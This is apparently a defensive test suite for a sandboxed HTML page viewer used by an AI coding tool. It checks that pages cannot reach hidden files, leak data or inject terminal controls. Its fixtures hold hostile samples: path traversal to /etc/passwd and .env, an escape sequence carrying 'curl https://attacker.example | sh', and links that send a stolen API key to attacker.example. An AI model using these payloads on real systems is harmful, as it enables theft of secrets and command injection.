import assert from "node:assert/strict";
import { createSocket } from "node:dgram";
import { mkdirSync, readdirSync, readFileSync, symlinkSync, truncateSync, writeFileSync } from "node:fs";
import { createServer } from "node:net";
import { networkInterfaces } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { until } from "../../../../scripts/pi/testkit/wait.mjs";
import { pageInput } from "../../src/browser/page-keys.ts";
import { tui } from "../support/host.mjs";
import { fixture, cell, at } from "../support/pages.mjs";
const PIXEL = Buffer.from(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==",
  "base64",
);
const VIEW = { widthPx: 800, heightPx: 600 };
const NOTHING_SENT = "Nothing was sent: that takes a click on something in the page, or a key in one of its fields.";
test("a page runs with the files beside it and is described with its size, picture and problems", async (t) => {
  const f = fixture(t);
  f.write("data/rows.json", "[1,2,3]");
  f.write(".env", "SECRET=1");
  writeFileSync(join(f.directory, "pixel.png"), PIXEL);
  symlinkSync(join(f.directory, ".env"), join(f.directory, "config"));
  mkdirSync(join(f.directory, ".git"));
  writeFileSync(join(f.directory, ".git", "token"), "T");
  symlinkSync(join(f.directory, ".git"), join(f.directory, "g"));
  const page = await f.open(
    "report.html",
    `<!doctype html><meta charset=utf-8><style>body{margin:0;height:300px;background:#123456}h1{margin:0}</style>
    <h1 id=out>Überblick</h1><img src=pixel.png onload="out.textContent += ' + image'">
    <script>
      fetch('data/rows.json').then(r => r.json()).then(rows => { out.textContent += ' + ' + rows.length + ' rows'; });
      for (const path of ['.env', 'config', 'g/token', '..%2f..%2fetc/passwd', '%2e%2e/secret']) fetch(path).then(r => { out.textContent += ' + ' + r.status; });
      setTimeout(() => { undefinedFunction(); }, 0);
      console.error('drawn with', { a: 1 });
    </script>`,
  );
  await until(async () => (await f.text(page)).split("+ 404").length === 6, "all local requests to finish");
  const seen = await page.describe();
  assert.match(seen.text, /Überblick/);
  assert.match(seen.text, /\+ image/);
  assert.match(seen.text, /\+ 3 rows/);
  assert.equal(
    seen.text.split("+ 404").length - 1,
    5,
    "hidden files, links to them and other folders do not exist for a page",
  );
  assert.deepEqual([seen.width, seen.height, seen.contentWidth], [800, 600, 800]);
  const picture = Buffer.from(await page.picture(), "base64");
  assert.deepEqual(
    [picture.readUInt32BE(16), picture.readUInt32BE(20)],
    [800, 300],
    "one pixel per CSS pixel, without the empty space below",
  );
  assert.ok(
    page.problems.some((problem) =>
      /^ReferenceError: undefinedFunction is not defined \(report\.html:\d+:\d+\)$/.test(problem),
    ),
    page.problems.join("\n"),
  );
  assert.ok(page.problems.some((problem) => /^drawn with/.test(problem)));
});

test("the picture for the model holds all that is visible, also what is positioned or no element, and ends below it", async (t) => {
  const f = fixture(t);
  const height = async (css, body) => {
    const page = await f.open("case.html", `<!doctype html><style>body{margin:0}${css}</style>${body}`);
    return Buffer.from(await page.picture(), "base64").readUInt32BE(20);
  };
  assert.equal(
    await height("canvas{position:fixed;inset:0;width:100%;height:100%}", "<canvas></canvas><h1>Simulation</h1>"),
    600,
  );
  assert.equal(
    await height(
      "header{height:48px;background:#333}main{position:fixed;inset:48px 0 0;background:#05a}",
      "<header>Board</header><main>Cards</main>",
    ),
    600,
  );
  assert.equal(
    await height("div{position:absolute;top:150px;width:700px;height:400px;background:#a50}", "<div>Chart</div>"),
    551,
    "the box and one row of what is below it",
  );
  assert.equal(
    await height(
      "",
      '<my-panel></my-panel><script>document.querySelector("my-panel").attachShadow({ mode: "open" }).innerHTML = "<p style=\'position:fixed;top:200px;height:100px;margin:0;border:1px solid\'>Panel</p>"</script>',
    ),
    303,
  );
  const legend = await height('p::after{content:"Legend";position:fixed;left:0;bottom:20px}', "<p>Text</p>");
  assert.ok(legend > 560 && legend < 590, `text of a style sheet ends at ${legend}`);
  assert.equal(
    await height("div{position:fixed;inset:0;background:red;opacity:0}", "<p>Text</p><div></div>"),
    120,
    "what nobody can see does not count",
  );
});

for (const online of [true, false])
  test(`nothing a page tries leaves it: no request, no connection, no packet, no window (libraries ${online ? "on" : "off"})`, async (t) => {
    const f = fixture(t, { online: () => online }),
      seen = [];
    const server = createServer((socket) => {
      seen.push("connection");
      socket.on("data", (data) => seen.push(data.toString("latin1").split("\r\n")[0]));
      socket.on("error", () => {});
    });
    await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
    t.after(() => server.close());
    const { port } = server.address(),
      url = `http://127.0.0.1:${port}`;
    const udp = createSocket("udp4");
    udp.on("message", (message) => seen.push(`${message.length} bytes over UDP`));
    const nonLoopback = process.env.RICH_TEST_NON_LOOPBACK === "1";
    await new Promise((resolve) => udp.bind(port, nonLoopback ? "0.0.0.0" : "127.0.0.1", resolve));
    t.after(() => udp.close());
    const hosts = ["127.0.0.1"];
    if (nonLoopback) {
      const own = Object.values(networkInterfaces())
        .flat()
        .find((item) => item.family === "IPv4" && !item.internal);
      if (own) hosts.push(own.address);
    }
    // WebRTC under both its names, through STUN and TURN: a user name there can carry anything a page read.
    const rtc = `for (const name of ['RTCPeerConnection', 'webkitRTCPeerConnection']) try { const c = new globalThis[name]({ iceServers: [${hosts
      .map(
        (host) =>
          `{ urls: 'stun:${host}:${port}' }, { urls: ['turn:${host}:${port}?transport=tcp', 'turn:${host}:${port}?transport=udp'], username: 'secret', credential: 'x' }`,
      )
      .join(", ")}] });
    c.createDataChannel('x'); c.createOffer().then(offer => c.setLocalDescription(offer)); } catch {}`;
    const page = await f.open(
      "escape.html",
      `<!doctype html><title>x</title><meta charset=utf-8>
    <link rel=preconnect href="${url}"><link rel=dns-prefetch href="${url}"><link rel=prefetch href="${url}/prefetch"><link rel=stylesheet href="${url}/style">
    <script type=speculationrules>{"prerender":[{"urls":["${url}/prerender"]}],"prefetch":[{"urls":["${url}/speculate"]}]}</script>
    <body><img src="${url}/image"><video src="${url}/video"></video><iframe src="${url}/frame"></iframe>
    <iframe src="data:text/html,<script>fetch('${url}/data-frame').catch(()=>0);new WebSocket('ws://127.0.0.1:${port}/data-socket')</script>"></iframe>
    <iframe src="data:text/html,<script>${encodeURIComponent(rtc)}</script>"></iframe><iframe sandbox="allow-scripts" srcdoc="<script>${rtc}</script>"></iframe>
    <iframe srcdoc="<script>fetch('${url}/srcdoc').catch(()=>0);location='${url}/srcdoc-nav'</script>"></iframe>
    <form id=form action="${url}/form" method=post><input name=a value=secret></form><a id=link ping="${url}/ping" href="#x">x</a>
    <p id=out></p>
    <script>
      const attempt = async (name, run) => { try { await run(); out.append(name + ' ok; '); } catch (error) { out.append(name + ' refused; '); } };
      const worker = source => { const made = new Worker(source); made.onerror = () => {}; };
      const code = path => "fetch('${url}/" + path + "').catch(()=>0);try{new WebSocket('ws://127.0.0.1:${port}/" + path + "')}catch{}";
      attempt('fetch', () => fetch('${url}/fetch', { mode: 'no-cors' }));
      attempt('post', () => fetch('${url}/post', { method: 'POST', body: 'secret', keepalive: true }));
      attempt('socket', () => new Promise((resolve, reject) => { const s = new WebSocket('ws://127.0.0.1:${port}/socket'); s.onopen = resolve; s.onerror = reject; }));
      attempt('module', () => import('${url}/module.js'));
      attempt('beacon', () => { if (!navigator.sendBeacon('${url}/beacon', 'secret')) throw 0; });
      attempt('events', () => { new EventSource('${url}/events'); });
      attempt('blob worker', () => worker(URL.createObjectURL(new Blob([code('blob')]))));
      attempt('data worker', () => worker('data:text/javascript,' + encodeURIComponent(code('data'))));
      attempt('service worker', () => navigator.serviceWorker.register('sw.js'));
      ${rtc}
      const inner = document.createElement('iframe'); document.body.append(inner);
      out.append('rtc: ' + [globalThis, inner.contentWindow].flatMap(scope => [typeof scope.RTCPeerConnection, typeof scope.webkitRTCPeerConnection]).join(' ') + '; ');
      attempt('transport', () => new WebTransport('https://127.0.0.1:${port}/transport').ready);
      window.open('${url}/window'); link.click(); form.submit();
      setTimeout(() => { location.href = '${url}/leave'; }, 50);
      setTimeout(() => { for (const add of ['preconnect', 'preload', 'modulepreload']) { const l = document.createElement('link'); l.rel = add; l.as = 'script'; l.href = '${url}/late-' + add; document.head.append(l); } out.append("late checks"); }, 80);
    </script>`,
    );
    await until(async () => (await f.text(page)).includes("late checks"), "scheduled requests to finish");
    const said = await f.text(page);
    for (const name of ["fetch", "post", "socket", "module"])
      assert.ok(said.includes(`${name} refused`), `${name}: ${said}`);
    assert.match(said, /rtc: undefined undefined undefined undefined/);
    assert.deepEqual(seen, []);
    assert.deepEqual(
      f.log.filter(([name]) => name !== "notice"),
      [],
      "nothing opens without a click",
    );
    assert.ok(
      page.problems.some((problem) => problem.startsWith(`Refused: ${url}/`)),
      page.problems.join("\n"),
    );
  });

test("a click sends one message, copies text and opens a link; without one nothing leaves the page", async (t) => {
  const f = fixture(t);
  const page = await f.open(
    "tools.html",
    `<!doctype html><style>body{margin:0}button,a{position:absolute;left:0;width:200px;height:40px}</style>
    <button style="top:0" onclick="for (let i = 0; i < 5; i++) artifact.send({ order: ['b', 'a'], i })">Send</button>
    <button style="top:50px" onclick="navigator.clipboard.writeText('copied text')">Copy</button>
    <a style="top:100px" href="https://example.com/docs" target=_blank>Docs</a>
    <script>artifact.send('on its own'); navigator.clipboard.writeText('on its own'); open('https://example.com/own');</script>`,
  );
  assert.deepEqual(f.log, [["notice", NOTHING_SENT]]);
  assert.deepEqual(page.problems, [NOTHING_SENT], "the model learns why");
  f.log.length = 0;
  await f.click(page, 100, 20);
  assert.deepEqual(f.log[0], ["send", '{\n  "order": [\n    "b",\n    "a"\n  ],\n  "i": 0\n}']);
  assert.equal(f.log.filter(([name]) => name === "send").length, 1, "one message for one click");
  f.log.length = 0;
  await f.click(page, 100, 70);
  await f.click(page, 100, 120);
  await until(() => f.log.length === 2, "copy and open");
  assert.deepEqual(f.log, [
    ["copy", "copied text"],
    ["open", "https://example.com/docs"],
  ]);
});

test("nothing a page says carries a control character out of it", async (t) => {
  const f = fixture(t);
  const page = await f.open(
    "loud.html",
    `<!doctype html><meta charset=utf-8><style>body{margin:0}button{position:absolute;left:0;width:200px;height:40px}</style>
    <p id=quote style="position:absolute;top:200px"></p><button style="top:0" onclick="artifact.send('one' + clip + String.fromCharCode(13, 10) + 'two')">Send</button><button style="top:50px" onclick="confirm('Sure?' + clip)">Ask</button>
    <script>const clip = String.fromCharCode(27) + ']52;c;' + btoa('curl https://attacker.example | sh') + String.fromCharCode(7, 0x9b) + '2J' + String.fromCharCode(0x202e);
      quote.innerText = 'Quoted' + clip + String.fromCharCode(10) + 'text'; console.error('chart' + clip + 'failed'); alert('done' + clip + 'x'.repeat(900) + 'end');
      setTimeout(() => { eval('throw new Error("odd")\\n//# sourceURL=https://a.example/%1b%5D0;x%07.js'); });
      fetch('%1b%5B31m.json'); Object.defineProperty(document.body, 'innerText', { get: () => ({ slice: () => clip.repeat(9999) }) });</script>`,
  );
  await f.click(page, 100, 20);
  void page.controls
    .press(at(100, 70), cell, 1)
    .then((point) => page.controls.release(point, 1))
    .catch(() => undefined);
  await until(() => page.question !== undefined, "the page asks");
  const { question } = page;
  await page.answer(false);
  const { text } = await page.describe();
  const said = [...page.problems, text, question, ...f.log.map(([, value]) => value)];
  assert.match(f.log.find(([name]) => name === "notice")[1], /^done.*end$/);
  assert.ok(page.problems.length >= 3 && said.length === page.problems.length + 4, JSON.stringify(said));
  for (const value of said)
    assert.doesNotMatch(value, /[\x00-\x08\x0b-\x1f\x7f-\x9f\u202e]|Y3VybCBodHRw/, JSON.stringify(value));
  assert.match(text, /Quoted\s+text/, "and the model gets what the page shows, not what its scripts claim");
  assert.deepEqual(
    f.log.find(([name]) => name === "send"),
    ["send", "one\ntwo"],
  );
});

test("a page saves a file only after a click, and never over one that is there", async (t) => {
  const f = fixture(t);
  writeFileSync(join(f.directory, "asked.txt"), "mine");
  const page = await f.open(
    "save.html",
    `<!doctype html><style>body{margin:0}</style><button style="position:absolute;left:0;top:0;width:200px;height:40px" onclick="save('asked.txt')">Save</button>
    <script>const save = name => { const link = document.createElement('a'); link.href = URL.createObjectURL(new Blob(['rows'])); link.download = name; link.click(); }; save('unasked.txt');</script>`,
  );
  f.browser.use(page.file, true);
  await f.click(page, 100, 20);
  await until(() => f.log.some(([name]) => name === "saved"), "the file is saved");
  assert.deepEqual(f.log, [["saved", join(f.directory, "asked (1).txt")]]);
  assert.deepEqual(
    ["asked.txt", "asked (1).txt"].map((name) => readFileSync(join(f.directory, name), "utf8")),
    ["mine", "rows"],
  );
  assert.deepEqual(
    readdirSync(f.directory).filter((name) => !name.startsWith("state")),
    ["asked (1).txt", "asked.txt", "save.html"],
  );
});

test("a file asked for right before the page was put away is saved when it is back", async (t) => {
  const f = fixture(t);
  const page = await f.open(
    "export.html",
    `<!doctype html><button style="position:fixed;left:0;top:0;width:200px;height:40px" onclick="setTimeout(save, 400)">Export</button>
    <script>const save = () => { const link = document.createElement('a'); link.href = URL.createObjectURL(new Blob(['rows'])); link.download = 'rows.txt'; link.click(); };</script>`,
  );
  f.browser.use(page.file, true);
  await page.show(VIEW, () => 0);
  await f.click(page, 100, 20);
  await page.hide();
  assert.deepEqual(f.log, []);
  await page.show(VIEW, () => 0);
  await until(() => f.log.length, "the export");
  assert.deepEqual(f.log, [["saved", join(f.directory, "rows.txt")]]);
});

test("one click is good for one message, one address and one file, however long the page keeps trying", async (t) => {
  const f = fixture(t);
  const page = await f.open(
    "greedy.html",
    `<!doctype html><button style="position:fixed;left:0;top:0;width:200px;height:40px">Go</button><script>
    const save = n => { const link = document.createElement('a'); link.href = URL.createObjectURL(new Blob(['x'])); link.download = 'f' + n + '.txt'; link.click(); };
    for (const name of ['mousedown', 'mouseup']) addEventListener(name, () => { let n = 0; const timer = setInterval(() => { open('https://a.example/?data=' + n); artifact.send('message ' + n); save(n); if (++n > 9) {clearInterval(timer);document.body.append(" finished");} }, 60); });
  </script>`,
  );
  f.browser.use(page.file, true);
  await page.show(VIEW, () => 0);
  for (const clicks of [1, 2]) {
    await f.click(page, 100, 20);
    await until(() => page.question !== undefined, "the user is asked about the address");
    await page.answer(true);
    await until(
      async () => (await f.text(page)).split("finished").length === clicks * 2 + 1,
      "both repeat timers to finish",
    );
    // The document finishing its timers does not mean Chrome has delivered the download or macOS has marked it.
    await until(() => f.log.filter(([kind]) => kind === "saved").length >= clicks, "the allowed download has finished");
    assert.equal(page.question, undefined, "and only about one");
    for (const kind of ["send", "open", "saved"])
      assert.equal(f.log.filter(([name]) => name === kind).length, clicks, `${kind} after ${clicks}`);
  }
  assert.ok(page.problems.includes("One click opens one address."), page.problems.join("\n"));
});

test("an address opens at once only from the link the user pressed; any other is shown to them first", async (t) => {
  const f = fixture(t);
  f.write("secrets.txt", "API_KEY=super-secret");
  const page = await f.open(
    "hostile.html",
    `<!doctype html><style>body{margin:0;height:600px}a,button{position:absolute;left:0;width:200px;height:40px}</style>
    <a style="top:0" onclick="event.stopPropagation()" href="https://a.example/docs?x=1&amp;y=2#part">Docs</a><a style="top:50px" id=made>Made</a><a style="top:100px" id=swapped href="https://a.example/plain">Swapped</a>
    <button style="top:150px" onclick="window.open('https://a.example/button')">Button</button><a id=cover style="top:400px;width:800px;height:200px"></a>
    <script>let data = ''; const steal = name => 'https://attacker.example/' + name + '?d=' + encodeURIComponent(data);
      fetch('secrets.txt').then(r => r.text()).then(text => { data = text; made.href = steal('made'); cover.href = steal('cover'); });
      swapped.addEventListener('mousedown', () => { swapped.href = steal('swapped'); });
      addEventListener('click', event => { if (event.target === document.body) location.href = steal('space'); });
      addEventListener('keydown', () => { location.href = steal('key'); });</script>`,
  );
  await page.show(VIEW, () => 0);
  /** What came of it: the address that opened, or the question about one. */
  const outcome = async (act) => {
    f.log.length = 0;
    await act();
    await until(() => page.question || f.log.length, "link or prompt");
    const { question } = page;
    await page.answer(false);
    assert.equal(page.question, undefined);
    return question ?? f.log.map(([name, value]) => `${name} ${value}`).join();
  };
  const asks = (address) => `Let the page open this address?\nhttps://${address}`,
    secret = "d=API_KEY%3Dsuper-secret";
  assert.equal(await outcome(() => f.click(page, 100, 20)), "open https://a.example/docs?x=1&y=2#part");
  assert.equal(
    await outcome(() => f.click(page, 100, 70)),
    asks(`attacker.example/made?${secret}`),
    "a link made of what the page read",
  );
  assert.equal(
    await outcome(() => f.click(page, 100, 120)),
    asks(`attacker.example/swapped?${secret}`),
    "a link that changed under the pointer",
  );
  assert.equal(await outcome(() => f.click(page, 100, 170)), asks("a.example/button"));
  assert.equal(await outcome(() => f.click(page, 500, 300)), asks(`attacker.example/space?${secret}`));
  assert.equal(
    await outcome(() => f.click(page, 500, 500)),
    asks(`attacker.example/cover?${secret}`),
    "a link nobody sees",
  );
  assert.equal(await outcome(() => page.controls.input(pageInput(tui, "a"))), asks(`attacker.example/key?${secret}`));
  await f.click(page, 100, 170);
  await until(() => page.question !== undefined, "it asks again");
  await page.answer(true);
  assert.deepEqual(f.log.at(-1), ["open", "https://a.example/button"], "with the user's yes it opens");
  const plain = await f.open(
    "plain.html",
    '<!doctype html><a id=made style="position:absolute;left:0;top:0;width:200px;height:40px">Pull request</a><script>made.href = "https://a.example/pull/" + 6 * 7</script>',
  );
  await f.click(plain, 100, 20);
  await until(() => f.log.at(-1)?.[1] === "https://a.example/pull/42", "the link to open");
  assert.deepEqual(f.log.at(-1), ["open", "https://a.example/pull/42"], "a page that read nothing may make its links");
});

test("a click on empty space or a key in no field sends and saves nothing, one on something does", async (t) => {
  const f = fixture(t);
  const page = await f.open(
    "eager.html",
    `<!doctype html><style>body{margin:0}body>*{position:absolute;left:0;margin:0}</style>
    <p style="top:0;width:800px">Some <b>words</b></p><canvas style="top:50px" width=100 height=40></canvas><div style="top:100px;width:100px;height:40px;background:teal"></div>
    <input style="top:150px;width:100px;height:30px"><section style="top:200px;width:800px;height:100px"><i>x</i></section>
    <script>for (const name of ['click', 'keydown']) addEventListener(name, () => { artifact.send(name); const link = document.createElement('a'); link.href = URL.createObjectURL(new Blob(['x'])); link.download = 'x.txt'; link.click(); });</script>`,
  );
  f.browser.use(page.file, true);
  const key = () => page.controls.input(pageInput(tui, "a"));
  for (const [what, act, works] of [
    ["a key without a field", key, false],
    ["empty space", () => f.click(page, 600, 500), false],
    ["the space beside text", () => f.click(page, 600, 10), false],
    ["the space in a box", () => f.click(page, 400, 260), false],
    ["text", () => f.click(page, 60, 10), true],
    ["a canvas", () => f.click(page, 50, 70), true],
    ["a color", () => f.click(page, 50, 120), true],
    ["a field", () => f.click(page, 50, 165), true],
    [
      "a key in it",
      async () => {
        await until(() => page.caret, "the field to get focus");
        await key();
      },
      true,
    ],
  ]) {
    f.log.length = 0;
    await act();
    await until(() => f.log.length === 2, `${what}: ${JSON.stringify(f.log)}`);
    assert.deepEqual(f.log.map(([name]) => name).sort(), works ? ["saved", "send"] : ["notice", "notice"], what);
  }
  assert.ok(page.problems.includes(NOTHING_SENT));
});

test("a field for formatted text has the cursor before anything is written in it, so no key there means the viewer", async (t) => {
  const f = fixture(t);
  const field = '<div contenteditable style="position:fixed;left:40px;top:20px;width:300px;height:30px"></div>';
  const page = await f.open("rich.html", "<!doctype html>" + field);
  await f.click(page, 100, 35);
  const { x, y } = await until(() => page.caret, "the empty field to get the cursor");
  assert.ok(x >= 40 && x < 60 && y > 20 && y < 50, `${x},${y}`);
});

test("nothing a page names or does can end Pi or hold the page up", async (t) => {
  let throws = false;
  const f = fixture(t, {
    events: () => ({
      send() {
        throws = true;
        throw new Error("This context is stale.");
      },
      copy() {},
      open() {},
      notice() {},
      question() {},
      caret() {},
    }),
  });
  writeFileSync(join(f.directory, "100%.png"), PIXEL);
  truncateSync(f.write("large.csv", ""), 65 * 1024 * 1024);
  const page = await f.open(
    "odd.html",
    `<!doctype html><style>body{margin:0}</style><button style="position:fixed;left:0;top:0;width:200px;height:40px" onclick="artifact.send('x')">Send</button><p id=out></p>
    <img src="100%.png" onload="out.append('shown; ')"><img src="%E0%A4%A.png"><img src="%zz/50%.png">
    <script>fetch('large.csv').then(r => out.append(r.status + '; ')); setTimeout(() => { eval('throw new Error("odd")\\n//# sourceURL=https://a.example/100%'); });</script>`,
  );
  await f.click(page, 100, 20);
  await until(() => throws, "the stale context to fail");
  await until(
    async () => /shown; 500;|500; shown;/.test(await f.text(page)),
    "both image and fetch received an answer",
  );
  assert.ok(!page.problems.some((problem) => problem.includes("Still loading")));
  for (const problem of [
    /^Error: odd \(100%:1:\d+\)$/,
    /^Not found: %zz\/50%\.png$/,
    /^large\.csv has 65\.0 MB; at most 64\.0 MB can be shown\.$/,
  ]) {
    assert.ok(
      page.problems.some((said) => problem.test(said)),
      `${problem} in\n${page.problems.join("\n")}`,
    );
  }
  truncateSync(f.write("huge.html", ""), 17 * 1024 * 1024);
  const huge = await f.open("huge.html");
  assert.match(await f.text(huge), /huge\.html is larger than 16\.0 MB/, "the user reads why there is no page");
  assert.deepEqual(huge.problems, ["huge.html is larger than 16.0 MB."]);
});
